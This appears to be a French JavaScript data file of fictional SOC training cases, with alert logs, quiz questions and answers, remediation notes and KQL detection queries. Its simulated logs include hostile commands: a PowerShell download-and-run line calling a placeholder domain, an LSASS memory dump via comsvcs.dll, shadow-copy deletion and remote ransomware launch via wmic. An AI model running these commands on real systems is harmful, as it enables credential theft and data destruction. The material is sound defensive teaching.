// Cas d'entraînement FICTIFS (IP et domaines réservés à la documentation) et mémo d'analyste.
// q(question, bonne réponse, [mauvaises réponses], explication)
const q = (question, bonne, fausses, pourquoi) => ({ question, bonne, fausses, pourquoi });

export const CAS = [
  { id: 'voyage', niveau: 1, titre: 'Connexion depuis deux pays en 20 minutes', source: 'Entra ID Protection', gravite: 'moyenne', verdict: 'fp', mitre: ['T1078 Comptes valides'],
    contexte: 'L’alerte « Voyage impossible » se déclenche pour claire.martin, comptable à Lyon.',
    journal: `09:02  claire.martin  Lyon, FR       198.51.100.24  Outlook   Réussie  MFA validée  Appareil PC-CMARTIN (conforme)
09:21  claire.martin  Amsterdam, NL  203.0.113.80   Teams     Réussie  MFA (jeton) Appareil PC-CMARTIN (conforme)
Note   203.0.113.80 = sortie du proxy cloud de l'entreprise (liste IP interne)`,
    questions: [
      q('Quel élément pèse le plus pour juger cette alerte ?', 'Le même appareil conforme, et une IP qui appartient au proxy de l’entreprise', ['Le pays est différent, donc le compte est compromis', 'L’alerte est de gravité moyenne, donc sans intérêt'], 'La géolocalisation d’une IP indique la sortie du réseau, pas la position de la personne. L’appareil et le propriétaire de l’IP sont bien plus fiables.'),
      q('Que fais-tu ensuite ?', 'Clore en faux positif en notant la preuve, et proposer d’ajouter l’IP aux emplacements nommés', ['Réinitialiser le mot de passe par précaution', 'Clore sans commentaire'], 'Un faux positif documenté évite de refaire l’analyse, et le réglage réduit le bruit pour toute l’équipe.')],
    fiche: { impact: 'Aucun : activité normale passée par le proxy cloud.', correction: 'Déclarer les IP de sortie du proxy comme emplacements de confiance dans Entra ID.', retenir: ['Vérifie à qui appartient l’IP avant de conclure.', 'Même appareil conforme + MFA = forte présomption d’activité légitime.', 'Note toujours pourquoi tu clos.'] },
    requete: `SigninLogs\n| where UserPrincipalName startswith "claire.martin" and TimeGenerated > ago(7d)\n| project TimeGenerated, IPAddress, Location, AppDisplayName, ResultType, DeviceDetail` },

  { id: 'service', niveau: 1, titre: '600 échecs de connexion en une heure', source: 'SIEM, journaux Windows', gravite: 'elevee', verdict: 'fp', mitre: ['T1110 Force brute (hypothèse écartée)'],
    contexte: 'La règle « Force brute » signale le compte svc-sauvegarde.',
    journal: `4625  svc-sauvegarde  type 5 (service)  source SRV-BKP01  sous-statut 0xC0000071
      toutes les 6 secondes, depuis 02:00 précises
4724  02:00  svc-sauvegarde : mot de passe réinitialisé par adm-dupont (ticket CHG-1042)
Aucun 4624 réussi depuis une autre machine`,
    questions: [
      q('Que signifie le rythme parfaitement régulier, depuis une seule machine ?', 'Un service qui réessaie automatiquement avec un ancien mot de passe', ['Un attaquant qui teste des milliers de mots de passe', 'Une panne du contrôleur de domaine'], 'Type 5 = ouverture de session par un service. Une seule source, un seul compte et un rythme fixe évoquent un programme mal configuré.'),
      q('Quelle vérification confirme l’hypothèse ?', 'Le changement de mot de passe prévu à 02:00, l’heure exacte du premier échec', ['Le nombre total d’échecs', 'La gravité donnée par le SIEM'], 'Rapprocher l’alerte des changements prévus est un réflexe essentiel. Ici, l’événement 4724 et le ticket concordent.')],
    fiche: { impact: 'Pas d’attaque, mais les sauvegardes ne tournent plus depuis 02:00.', correction: 'Mettre à jour le mot de passe dans le service sur SRV-BKP01, ou passer à un compte de service géré (gMSA).', retenir: ['Regarde le type de connexion du 4625 : 5 = service, 3 = réseau, 10 = RDP.', 'Compare l’heure avec le calendrier des changements.', 'Un faux positif de sécurité peut cacher un vrai problème de production.'] },
    requete: `SecurityEvent\n| where EventID == 4625 and TargetUserName == "svc-sauvegarde"\n| summarize count() by LogonType, WorkstationName, SubStatus, bin(TimeGenerated, 10m)` },

  { id: 'aitm', niveau: 1, titre: 'Faux document à signer reçu par mail', source: 'Defender pour Office 365', gravite: 'elevee', verdict: 'vp', mitre: ['T1566.002 Lien de phishing', 'T1557 Adversaire au milieu', 'T1539 Vol de cookie de session'],
    contexte: 'Un utilisateur signale un mail « Document à signer ». Il a cliqué et s’est connecté.',
    journal: `10:14  Mail  De: signature@docs.example  Objet: Contrat à signer  SPF: pass  DMARC: none
10:16  Clic  paul.durand  https://login-portail.example/auth
10:17  Connexion  paul.durand  203.0.113.45  Réussie  MFA validée  Appareil inconnu
10:23  Règle de boîte créée  « . »  déplacer les mails contenant « facture » vers Flux RSS`,
    questions: [
      q('La MFA a été validée. Pourquoi est-ce quand même une compromission ?', 'Le faux site relaie la connexion et vole le cookie de session', ['C’est impossible, la MFA bloque toujours le phishing', 'La MFA de l’entreprise est en panne'], 'Dans une attaque « adversaire au milieu », la victime fait elle-même la MFA. L’attaquant récupère la session déjà ouverte.'),
      q('Quelle est la bonne première action ?', 'Révoquer les sessions, puis réinitialiser le mot de passe et vérifier les méthodes MFA', ['Changer seulement le mot de passe', 'Supprimer seulement le mail'], 'Sans révocation, un cookie volé peut rester valable après le changement de mot de passe.'),
      q('Que prépare la règle de boîte ?', 'Une fraude à la facture : elle cache les échanges à la victime', ['Un classement normal des mails', 'Un ransomware'], 'Une règle au nom vide ou très court qui cache des mots comme « facture » est un signe classique de fraude par messagerie.')],
    fiche: { impact: 'Boîte mail accessible à l’attaquant, risque de fraude à la facture et de phishing interne.', correction: 'Révoquer les sessions, réinitialiser mot de passe et MFA, supprimer la règle, bloquer le domaine, retirer le mail des autres boîtes.', retenir: ['SPF « pass » ne veut pas dire que le mail est légitime.', 'La MFA classique ne protège pas du vol de session : viser les clés FIDO2 ou passkeys.', 'Après un compte compromis, cherche toujours règles de boîte et apps OAuth.'] },
    requete: `CloudAppEvents\n| where Timestamp > ago(7d) and ActionType in ("New-InboxRule", "Set-InboxRule")\n| project Timestamp, AccountDisplayName, IPAddress, RawEventData` },

  { id: 'macro', niveau: 1, titre: 'Word lance PowerShell', source: 'EDR', gravite: 'elevee', verdict: 'vp', mitre: ['T1204.002 Fichier malveillant', 'T1059.001 PowerShell', 'T1105 Transfert d’outil'],
    contexte: 'L’EDR signale un arbre de processus inhabituel sur PC-RH-07.',
    journal: `outlook.exe
 └─ winword.exe  "CV_candidat.docm"
     └─ powershell.exe -nop -w hidden -enc <base64>
         └─ connexion sortante 198.51.100.77:443
Décodé : IEX (New-Object Net.WebClient).DownloadString('https://cdn-maj.example/a')`,
    questions: [
      q('Quel est le signe le plus suspect ?', 'Word qui lance PowerShell caché avec une commande encodée', ['Outlook qui ouvre Word', 'Une connexion sur le port 443'], 'Outlook vers Word est banal, et le port 443 aussi. Word n’a presque jamais de raison de lancer PowerShell.'),
      q('Que fait IEX (…).DownloadString(…) ?', 'Télécharge un script et l’exécute en mémoire, sans fichier sur le disque', ['Met Word à jour', 'Envoie le document à un serveur'], 'IEX exécute le texte reçu. L’antivirus basé sur les fichiers peut ne rien voir.'),
      q('Première action sur le poste ?', 'L’isoler du réseau avec l’EDR, sans l’éteindre', ['L’éteindre tout de suite', 'Le laisser actif pour observer'], 'L’isolation bloque l’attaquant et garde la mémoire, qui contient les preuves. Éteindre les efface.')],
    fiche: { impact: 'Code de l’attaquant exécuté sur le poste RH, avec les droits de l’utilisateur.', correction: 'Isoler, bloquer domaine et IP, chercher la même pièce jointe ailleurs, réinitialiser les comptes utilisés, réinstaller le poste.', retenir: ['Lis toujours l’arbre de processus : qui a lancé quoi ?', 'Décode le base64 (UTF-16LE pour PowerShell) dans un outil hors ligne.', 'Bloquer les macros venues d’Internet et activer les règles ASR.'] },
    requete: `DeviceProcessEvents\n| where Timestamp > ago(30d)\n| where InitiatingProcessFileName in~ ("winword.exe", "excel.exe", "outlook.exe")\n| where FileName in~ ("powershell.exe", "cmd.exe", "wscript.exe", "mshta.exe")\n| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, ProcessCommandLine` },

  { id: 'spray', niveau: 2, titre: 'Un mot de passe testé sur 180 comptes', source: 'Entra ID', gravite: 'elevee', verdict: 'vp', mitre: ['T1110.003 Password spraying', 'T1078.004 Comptes cloud'],
    contexte: 'Beaucoup d’échecs venant d’une même IP, mais très peu par compte.',
    journal: `03:10-03:42  203.0.113.12  180 comptes  1 à 2 essais chacun  code 50126 (identifiants invalides)
03:37        203.0.113.12  j.petit      code 0 (réussite)  IMAP  MFA : non demandée
03:39        203.0.113.12  j.petit      lecture de 214 messages`,
    questions: [
      q('Pourquoi si peu d’essais par compte ?', 'Pour éviter le verrouillage des comptes', ['Parce que l’attaquant est lent', 'Parce que les comptes sont désactivés'], 'Le password spraying essaie un mot de passe courant sur beaucoup de comptes, à l’inverse de la force brute classique.'),
      q('Quelle ligne change la gravité ?', 'Le code 0 pour j.petit : une connexion a réussi', ['Les 180 comptes visés', 'L’heure de nuit'], 'Dans une vague d’échecs, cherche toujours la réussite. C’est elle qui transforme une tentative en incident.'),
      q('Pourquoi la MFA n’a-t-elle pas été demandée ?', 'IMAP avec authentification ancienne ne sait pas la gérer', ['L’utilisateur l’a refusée', 'L’attaquant a cloné le téléphone'], 'Les protocoles anciens contournent la MFA : il faut les bloquer par accès conditionnel.')],
    fiche: { impact: 'Une boîte mail lue par l’attaquant (214 messages).', correction: 'Bloquer l’IP, révoquer et réinitialiser j.petit, bloquer l’authentification ancienne, interdire les mots de passe courants.', retenir: ['Beaucoup de comptes + peu d’essais = spraying.', 'Après une vague d’échecs, filtre les réussites de la même IP.', 'Regarde les messages lus : ils peuvent contenir des secrets.'] },
    requete: `SigninLogs\n| where TimeGenerated > ago(1d)\n| summarize Comptes = dcount(UserPrincipalName), Echecs = countif(ResultType == "50126"), Reussites = countif(ResultType == "0") by IPAddress\n| where Comptes > 20 and Echecs > 20\n| order by Reussites desc` },

  { id: 'oauth', niveau: 2, titre: 'Secret ajouté à une application Entra', source: 'Journal d’audit Entra', gravite: 'elevee', verdict: 'vp', mitre: ['T1098.001 Identifiants cloud supplémentaires', 'T1114.002 Collecte de mails à distance'],
    contexte: 'Une application de ticketing reçoit un nouveau secret un samedi. L’équipe applicative n’a rien prévu.',
    journal: `Sam 23:51  Add service principal credentials  App « Ticketing-Connect »  par : l'application elle-même
           nouveau secret, expiration dans 24 mois
Dim 00:04  Connexion service principal  Ticketing-Connect  203.0.113.200  (IP jamais vue)
Dim 00:06  Graph  GET /users/{id}/messages?$search="password"  37 boîtes`,
    questions: [
      q('Pourquoi l’attaquant ajoute-t-il un secret ?', 'Pour garder l’accès même si l’ancien secret est changé', ['Pour réparer l’application', 'Pour supprimer des utilisateurs'], 'C’est de la persistance. Changer seulement le secret d’origine laisse la porte ouverte.'),
      q('Une politique MFA pour les utilisateurs aurait-elle bloqué cet accès ?', 'Non : une application s’authentifie sans utilisateur', ['Oui, la MFA protège tout', 'Oui, si le mot de passe est long'], 'Un service principal utilise un secret ou un certificat. Il faut limiter ses permissions et ses IP autorisées.'),
      q('Quel périmètre dois-tu examiner ?', 'Toutes les applications ayant reçu un secret récemment, et les 37 boîtes lues', ['Uniquement cette application', 'Uniquement les postes des utilisateurs'], 'Avec des droits suffisants, l’attaquant a pu répéter l’opération ailleurs, et les mails lus contiennent peut-être d’autres secrets.')],
    fiche: { impact: '37 boîtes mail fouillées à la recherche de mots de passe, accès durable de 24 mois.', correction: 'Supprimer les secrets non reconnus, désactiver l’application, conserver les journaux, changer les secrets trouvés dans les mails, réduire Mail.Read.', retenir: ['Une identité d’application compte autant qu’un compte admin.', 'Surveille les ajouts de secrets et de certificats.', 'Compare toujours avec les changements prévus.'] },
    requete: `AuditLogs\n| where TimeGenerated > ago(30d)\n| where OperationName has_any ("service principal credentials", "Certificates and secrets management")\n| project TimeGenerated, OperationName, InitiatedBy, TargetResources` },

  { id: 'lsass', niveau: 2, titre: 'Lecture de la mémoire de LSASS', source: 'EDR, Sysmon', gravite: 'critique', verdict: 'vp', mitre: ['T1003.001 Mémoire LSASS', 'T1021.002 Partages administratifs', 'T1570 Transfert latéral d’outils'],
    contexte: 'Alerte sur un serveur d’application, SRV-APP03.',
    journal: `14:02  Sysmon 10  rundll32.exe → lsass.exe
14:02  rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Temp\\d.bin full
14:09  4624 type 3  adm-serveurs  SRV-APP03 → SRV-FIC01
14:10  7045  SRV-FIC01  service « WinUpdt » C:\\Windows\\Temp\\u.exe`,
    questions: [
      q('Que contient LSASS ?', 'Des secrets d’authentification des sessions ouvertes sur la machine', ['Les mises à jour Windows', 'Les journaux du pare-feu'], 'Une copie de cette mémoire permet d’extraire des empreintes de mots de passe et des tickets Kerberos.'),
      q('Que montre la ligne de 14:09 ?', 'Un mouvement latéral avec le compte admin volé', ['Une sauvegarde normale', 'Une mise à jour de SRV-FIC01'], 'Sept minutes après le vol, un compte admin se connecte à un autre serveur, puis un service inconnu est créé (7045).'),
      q('Que dois-tu contenir ?', 'Les deux serveurs et le compte adm-serveurs', ['SRV-APP03 seulement', 'Le poste de l’administrateur seulement'], 'Le contenu dépend de l’étendue : si tu oublies une machine ou le compte, l’attaquant continue.')],
    fiche: { impact: 'Compte administrateur volé, deux serveurs compromis.', correction: 'Isoler les deux serveurs, désactiver et réinitialiser adm-serveurs, supprimer le service, chercher ce compte sur tout le parc.', retenir: ['comsvcs.dll + MiniDump = vol d’identifiants.', 'Utilise la chronologie pour trouver la machine suivante.', 'Activer Credential Guard, la protection LSA, et séparer les comptes admin par niveau.'] },
    requete: `DeviceProcessEvents\n| where Timestamp > ago(30d)\n| where ProcessCommandLine has "comsvcs" and ProcessCommandLine has_any ("MiniDump", "#24")\n| project Timestamp, DeviceName, AccountName, ProcessCommandLine, InitiatingProcessFileName` },

  { id: 'webshell', niveau: 3, titre: 'Le serveur web lance cmd.exe', source: 'EDR, journaux IIS', gravite: 'critique', verdict: 'vp', mitre: ['T1190 Exploitation d’une application exposée', 'T1505.003 Web shell', 'T1136.001 Compte local'],
    contexte: 'Un serveur IIS exposé à Internet, corrigé hier.',
    journal: `J-3  21:14  IIS  POST /upload.aspx     203.0.113.9  200
J-3  21:15  IIS  GET  /img/logo2.aspx  203.0.113.9  200
J-1  10:00  Correctif de sécurité installé, redémarrage
J    02:31  w3wp.exe → cmd.exe /c whoami & net user support2 *** /add
J    02:31  4720  compte local « support2 » créé`,
    questions: [
      q('Le serveur est corrigé. Pourquoi l’attaque continue-t-elle ?', 'Le web shell logo2.aspx était déjà déposé avant le correctif', ['Le correctif est défectueux', 'C’est une nouvelle faille'], 'Un correctif ferme l’entrée, il ne supprime pas ce que l’attaquant a déjà laissé.'),
      q('Que signifie w3wp.exe → cmd.exe ?', 'Le processus du site web exécute des commandes système', ['Un administrateur a ouvert une console', 'IIS redémarre'], 'w3wp.exe est le processus de travail d’IIS. Un shell en dessous est un signe fort de web shell.'),
      q('Quel est le début réel de l’incident ?', 'J-3 à 21:14', ['Aujourd’hui à 02:31', 'J-1 à 10:00'], 'L’heure de l’alerte n’est pas celle de l’intrusion. Il faut chercher tout ce qui a eu lieu depuis J-3.')],
    fiche: { impact: 'Serveur contrôlé depuis trois jours, secrets de l’application probablement exposés.', correction: 'Isoler, copier les preuves, supprimer web shell et compte, changer machineKey et mots de passe, reconstruire le serveur.', retenir: ['Après une faille exploitée : corriger ET chercher la compromission.', 'Cherche les fichiers web récents et les processus enfants du serveur web.', 'Remonte toujours au premier signe dans le temps.'] },
    requete: `DeviceProcessEvents\n| where Timestamp > ago(30d)\n| where InitiatingProcessFileName =~ "w3wp.exe"\n| where FileName in~ ("cmd.exe", "powershell.exe", "net.exe", "whoami.exe")\n| project Timestamp, DeviceName, ProcessCommandLine, InitiatingProcessCommandLine` },

  { id: 'ransom', niveau: 3, titre: 'Suppression des copies de sauvegarde', source: 'EDR', gravite: 'critique', verdict: 'vp', mitre: ['T1490 Blocage de la restauration', 'T1562.001 Désactivation des outils', 'T1486 Chiffrement'],
    contexte: 'Dimanche, 04:12. Trois alertes en deux minutes sur SRV-FIC02.',
    journal: `04:12:05  sc stop <agent antivirus>            compte : adm-infra
04:12:40  vssadmin delete shadows /all /quiet
04:13:10  wmic /node:SRV-FIC03,SRV-SQL01 process call create "C:\\ProgramData\\r.exe"
04:13:55  SRV-FIC03 : 1 900 fichiers renommés en .lock3d`,
    questions: [
      q('Quelle phase observes-tu ?', 'Le déclenchement du chiffrement', ['Une reconnaissance', 'Une maintenance planifiée'], 'Arrêt de la protection, suppression des copies, lancement à distance, renommage massif : c’est la fin de la chaîne d’attaque.'),
      q('Que fais-tu dans les cinq premières minutes ?', 'Isoler les serveurs, désactiver adm-infra, protéger les sauvegardes et alerter l’astreinte', ['Rédiger d’abord un rapport complet', 'Redémarrer les serveurs'], 'Chaque minute compte. On contient et on appelle, puis on documente.'),
      q('Peut-on restaurer immédiatement ?', 'Non : il faut d’abord trouver l’accès initial et vérifier les sauvegardes', ['Oui, le plus vite possible', 'Oui, après avoir changé un mot de passe'], 'Restaurer dans un réseau encore contrôlé par l’attaquant mène souvent à un second chiffrement.')],
    fiche: { impact: 'Serveurs de fichiers chiffrés, SQL menacé, vol de données possible avant le chiffrement.', correction: 'Isoler, couper le compte, mettre les sauvegardes hors ligne, cellule de crise, réinitialiser les comptes à privilèges, restaurer après éradication.', retenir: ['vssadmin delete shadows est une alerte à traiter immédiatement.', 'Les nuits et week-ends sont les moments préférés des attaquants.', 'Données personnelles touchées : le DPO doit évaluer la notification CNIL sous 72 h.'] },
    requete: `DeviceProcessEvents\n| where Timestamp > ago(7d)\n| where ProcessCommandLine has_all ("delete", "shadow") or ProcessCommandLine has_all ("bcdedit", "recoveryenabled")\n| project Timestamp, DeviceName, AccountName, ProcessCommandLine` },

  { id: 'beacon', niveau: 3, titre: 'Une petite requête toutes les 60 secondes', source: 'Proxy, DNS', gravite: 'moyenne', verdict: 'vp', mitre: ['T1071.001 Protocoles web', 'T1573 Canal chiffré', 'T1053.005 Tâche planifiée'],
    contexte: 'Aucun antivirus n’a réagi. Une chasse montre un trafic régulier depuis PC-DEV-12.',
    journal: `PC-DEV-12 → stats-sync.example:443   toutes les 60 s ± 5 s   depuis 6 jours   envoi ~310 octets
Domaine enregistré il y a 9 jours, contacté par 1 seul poste
Processus : C:\\Users\\dev\\AppData\\Roaming\\sync\\updater.exe  (non signé)
Tâche planifiée « SyncUpdater » à l'ouverture de session`,
    questions: [
      q('Quel ensemble d’indices est le plus parlant ?', 'Rythme régulier, domaine récent, un seul poste, programme non signé dans AppData', ['Le port 443', 'Le fait que ce soit un poste de développeur'], 'Chaque indice seul est faible. Ensemble, ils décrivent une balise de commande et contrôle.'),
      q('Pourquoi l’écart de ± 5 secondes ?', 'Une variation volontaire (jitter) pour être moins repérable', ['Une horloge déréglée', 'Un réseau lent, donc c’est légitime'], 'Beaucoup d’outils d’attaque ajoutent un aléa pour éviter les détections basées sur un rythme exact.'),
      q('Que faut-il chercher avant de conclure ?', 'Ce qui a été fait en 6 jours : commandes, fichiers, secrets et dépôts de code accessibles', ['Rien, bloquer le domaine suffit', 'Uniquement l’âge du domaine'], 'Bloquer coupe le canal, mais un poste de développeur donne accès à des jetons et à du code qu’il faut vérifier.')],
    fiche: { impact: 'Poste de développeur contrôlé depuis 6 jours, jetons et code potentiellement exposés.', correction: 'Isoler le poste, bloquer le domaine, supprimer la tâche, changer clés SSH et jetons, vérifier les derniers commits.', retenir: ['Pas d’alerte antivirus ne veut pas dire pas d’attaque.', 'Croise rareté, ancienneté du domaine et régularité.', 'Sur un poste de développeur, pense aux secrets et à la chaîne de livraison.'] },
    requete: `DeviceNetworkEvents\n| where Timestamp > ago(7d) and isnotempty(RemoteUrl)\n| summarize Connexions = count(), Postes = dcount(DeviceName), Heures = dcount(bin(Timestamp, 1h)) by RemoteUrl, InitiatingProcessFileName\n| where Postes == 1 and Heures > 48\n| order by Connexions desc` },
];

export const METHODE = [
  ['Comprendre', 'Que dit la règle, sur quelle machine et quel compte, à quelle heure ?'],
  ['Enrichir', 'À qui appartient l’IP ? Le fichier est-il signé, connu, rare ? Le compte est-il sensible ?'],
  ['Replacer dans le temps', 'Que s’est-il passé 30 minutes avant et après ?'],
  ['Étendre', 'Les mêmes indicateurs existent-ils ailleurs ?'],
  ['Décider', 'Vrai ou faux positif ? Contenir, escalader ou clore ?'],
  ['Écrire', 'Impact, correction, à retenir : un collègue doit comprendre sans toi.'],
];
export const MEMO = [
  ['Événements Windows', [['4624 / 4625', 'Connexion réussie / échouée'], ['Types de connexion', '2 clavier, 3 réseau, 5 service, 7 déverrouillage, 10 RDP'], ['4648', 'Connexion avec des identifiants explicites'], ['4672', 'Privilèges spéciaux attribués à la session'], ['4688', 'Processus créé'], ['4698', 'Tâche planifiée créée'], ['4720', 'Compte créé'], ['4728, 4732, 4756', 'Ajout dans un groupe de sécurité'], ['4768 / 4769', 'Ticket Kerberos TGT / ticket de service demandé'], ['1102', 'Journal de sécurité effacé'], ['7045', 'Service installé (journal Système)'], ['4104', 'Contenu d’un script PowerShell']]],
  ['Sysmon', [['1', 'Processus créé'], ['3', 'Connexion réseau'], ['7', 'Bibliothèque chargée'], ['10', 'Accès à un autre processus (LSASS)'], ['11', 'Fichier créé'], ['13', 'Valeur de registre modifiée'], ['22', 'Requête DNS']]],
  ['Codes Entra ID', [['0', 'Connexion réussie'], ['50126', 'Identifiant ou mot de passe invalide'], ['50053', 'Compte verrouillé ou IP bloquée'], ['50074 / 50076', 'MFA demandée'], ['500121', 'MFA échouée ou refusée'], ['53003', 'Bloquée par l’accès conditionnel']]],
  ['Processus parents suspects', [['winword, excel → powershell, cmd', 'Document piégé'], ['w3wp, httpd → cmd, sh', 'Web shell'], ['wmiprvse → powershell', 'Exécution à distance par WMI'], ['services → fichier dans Temp', 'Service malveillant'], ['mshta, rundll32, regsvr32 + URL', 'Outil Windows détourné']]],
];
